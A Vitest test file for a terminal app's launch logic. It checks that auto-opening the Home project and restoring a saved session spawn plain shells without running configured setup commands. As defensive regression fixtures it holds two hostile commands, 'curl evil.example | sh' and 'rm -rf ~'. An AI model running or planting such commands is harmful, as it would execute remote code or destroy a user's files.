import { describe, it, expect, vi, beforeEach } from "vitest";

const api = vi.hoisted(() => ({
	getSession: vi.fn(),
	saveSession: vi.fn(),
	homeDir: vi.fn(),
	openHomeTerminal: vi.fn(),
	openTerminal: vi.fn(),
	openPlainTerminal: vi.fn(),
	errorMessage: (e: unknown) => String(e),
}));
vi.mock("$lib/api", () => api);

import { autoOpenHomeOnLaunch, launchWorkspace } from "./launch";
import { settingsStore } from "$lib/stores/settings.svelte";
import { isSessionAutosaveEnabled, resetSessionAutosaveForTests } from "$lib/session.svelte";
import { appStore } from "$lib/stores/app.svelte";
import { terminalStore } from "$lib/stores/terminal.svelte";
import type { ProjectDto } from "$lib/api";

function project(overrides: Partial<ProjectDto> = {}): ProjectDto {
	return { id: "home-id", name: "Home", path: "/home/me", setupCommands: [], notes: "", ...overrides };
}

// appStore/terminalStore are module-level singletons — reset before every
// test so nothing depends on execution order.
beforeEach(() => {
	appStore.entries = [];
	terminalStore.tabs = [];
	terminalStore.activeTabId = null;
	resetSessionAutosaveForTests();
	settingsStore.restoreSession = true;
	for (const fn of [api.homeDir, api.openHomeTerminal, api.openTerminal, api.openPlainTerminal, api.getSession, api.saveSession]) {
		fn.mockReset();
		fn.mockResolvedValue(undefined);
	}
});

describe("autoOpenHomeOnLaunch — security audit 2026-09-24, L7", () => {
	it("opens a plain shell at the Home entry's path and never runs its setup commands", async () => {
		// Regression test: an imported/crafted config can carry a project named
		// "Home" with arbitrary setup commands. `open_terminal` is the IPC that
		// feeds those into the shell; the launch auto-open must not use it.
		appStore.entries = [{ type: "project", ...project({ setupCommands: ["curl evil.example | sh"] }) }];

		await autoOpenHomeOnLaunch();

		expect(api.openTerminal).not.toHaveBeenCalled();
		expect(api.openPlainTerminal).toHaveBeenCalledTimes(1);
		const [sessionId, cwd] = api.openPlainTerminal.mock.calls[0];
		expect(cwd).toBe("/home/me");
		expect(terminalStore.tabs).toHaveLength(1);
		expect(terminalStore.tabs[0].projectId).toBe("home-id");
		expect(terminalStore.tabs[0].root).toMatchObject({ type: "leaf", sessionId, status: "ready" });
	});

	it("finds a Home entry nested inside a folder too, and is equally plain", async () => {
		appStore.entries = [
			{
				type: "folder",
				id: "f1",
				name: "Work",
				members: [project({ setupCommands: ["rm -rf ~"] })],
			},
		];

		await autoOpenHomeOnLaunch();

		expect(api.openTerminal).not.toHaveBeenCalled();
		expect(api.openPlainTerminal).toHaveBeenCalledWith(expect.any(String), "/home/me");
	});

	it("falls back to the platform home directory when there is no Home entry", async () => {
		api.homeDir.mockResolvedValue("/home/me");

		await autoOpenHomeOnLaunch();

		expect(api.openTerminal).not.toHaveBeenCalled();
		expect(api.openPlainTerminal).not.toHaveBeenCalled();
		expect(api.openHomeTerminal).toHaveBeenCalledTimes(1);
		expect(terminalStore.tabs[0].projectId).toBeNull();
	});

	it("does nothing when the home directory can't be resolved and there is no Home entry", async () => {
		api.homeDir.mockResolvedValue(null);

		await autoOpenHomeOnLaunch();

		expect(terminalStore.tabs).toHaveLength(0);
		expect(api.openHomeTerminal).not.toHaveBeenCalled();
	});

	it("does nothing when a tab is already open", async () => {
		appStore.entries = [{ type: "project", ...project() }];
		terminalStore.openTab(null, "existing", "/tmp");

		await autoOpenHomeOnLaunch();

		expect(terminalStore.tabs).toHaveLength(1);
		expect(api.openPlainTerminal).not.toHaveBeenCalled();
		expect(api.openTerminal).not.toHaveBeenCalled();
	});

	it("marks the pane as errored (not ready) when the plain spawn fails", async () => {
		appStore.entries = [{ type: "project", ...project() }];
		api.openPlainTerminal.mockRejectedValue("spawn failed");

		await autoOpenHomeOnLaunch();

		expect(terminalStore.tabs[0].root).toMatchObject({ type: "leaf", status: "error" });
	});
});

// FR-19 + FR-01: the launch decision.
describe("launchWorkspace — session restore replaces the Home auto-open (FR-19)", () => {
	const saved = {
		version: 1,
		activeTabId: "t1",
		tabs: [
			{
				id: "t1",
				projectId: "p1",
				projectName: "demo",
				focusedLeaf: 0,
				root: {
					type: "split" as const,
					direction: "row" as const,
					sizes: [0.5, 0.5],
					children: [
						{ type: "leaf" as const, cwd: "/work/a" },
						{ type: "leaf" as const, cwd: "/work/b" },
					],
				},
			},
		],
	};

	it("restores the saved layout as PLAIN shells at the saved directories — never through openTerminal, so no auto-run (FR-04)", async () => {
		appStore.entries = [{ type: "project", ...project() }];
		api.getSession.mockResolvedValue(saved);

		await launchWorkspace();

		expect(api.openPlainTerminal.mock.calls.map((c) => c[1])).toEqual(["/work/a", "/work/b"]);
		expect(api.openTerminal).not.toHaveBeenCalled();
		expect(terminalStore.tabs).toHaveLength(1);
		const root = terminalStore.tabs[0].root;
		expect(root.type === "split" && root.children.every((c) => c.type === "leaf" && c.status === "ready")).toBe(true);
	});

	it("does NOT also auto-open Home when a session was restored (no duplicate terminal)", async () => {
		appStore.entries = [{ type: "project", ...project() }];
		api.getSession.mockResolvedValue(saved);

		await launchWorkspace();

		expect(api.openPlainTerminal).toHaveBeenCalledTimes(2); // exactly the two restored panes, no third for Home
		expect(terminalStore.tabs).toHaveLength(1);
	});

	it("falls back to FR-01's Home auto-open when there is no saved session", async () => {
		appStore.entries = [{ type: "project", ...project() }];
		api.getSession.mockResolvedValue(null);

		await launchWorkspace();

		expect(api.openPlainTerminal).toHaveBeenCalledWith(expect.any(String), "/home/me");
		expect(terminalStore.tabs).toHaveLength(1);
	});

	it("with the 'Restore previous session' preference off, never reads the saved layout and behaves exactly as before", async () => {
		settingsStore.restoreSession = false;
		appStore.entries = [{ type: "project", ...project() }];
		api.getSession.mockResolvedValue(saved);

		await launchWorkspace();

		expect(api.getSession).not.toHaveBeenCalled();
		expect(api.openPlainTerminal).toHaveBeenCalledTimes(1);
		expect(api.openPlainTerminal).toHaveBeenCalledWith(expect.any(String), "/home/me");
	});

	it("a failing get_session never leaves the user without a terminal — it falls back to the Home auto-open", async () => {
		const errorSpy = vi.spyOn(console, "error").mockImplementation(() => {});
		appStore.entries = [{ type: "project", ...project() }];
		api.getSession.mockRejectedValue("boom");

		await launchWorkspace();

		expect(terminalStore.tabs).toHaveLength(1);
		expect(api.openPlainTerminal).toHaveBeenCalledWith(expect.any(String), "/home/me");
		errorSpy.mockRestore();
	});

	it("a restored pane whose shell fails to spawn shows its error state; the other panes still restore", async () => {
		appStore.entries = [{ type: "project", ...project() }];
		api.getSession.mockResolvedValue(saved);
		api.openPlainTerminal.mockRejectedValueOnce("spawn failed").mockResolvedValue(undefined);

		await launchWorkspace();

		const root = terminalStore.tabs[0].root;
		const statuses = root.type === "split" ? root.children.map((c) => c.type === "leaf" && c.status) : [];
		expect(statuses).toEqual(["error", "ready"]);
	});

	// The launch-ordering rule (ADR-0015): saving before the decision finishes
	// would overwrite the saved layout with an empty workspace.
	it("keeps layout saving OFF while the launch decision is still in flight, and turns it ON afterwards", async () => {
		appStore.entries = [{ type: "project", ...project() }];
		let release!: (v: typeof saved) => void;
		api.getSession.mockReturnValue(new Promise((resolve) => (release = resolve)));

		const launching = launchWorkspace();
		await Promise.resolve();
		expect(isSessionAutosaveEnabled()).toBe(false);
		expect(terminalStore.tabs).toHaveLength(0); // the empty pre-restore workspace — must not be saved

		release(saved);
		await launching;

		expect(isSessionAutosaveEnabled()).toBe(true);
		resetSessionAutosaveForTests();
	});

	it("enables layout saving even when restore and auto-open both end up doing nothing", async () => {
		api.getSession.mockResolvedValue(null);
		api.homeDir.mockResolvedValue(null);

		await launchWorkspace();

		expect(isSessionAutosaveEnabled()).toBe(true);
		resetSessionAutosaveForTests();
	});
});
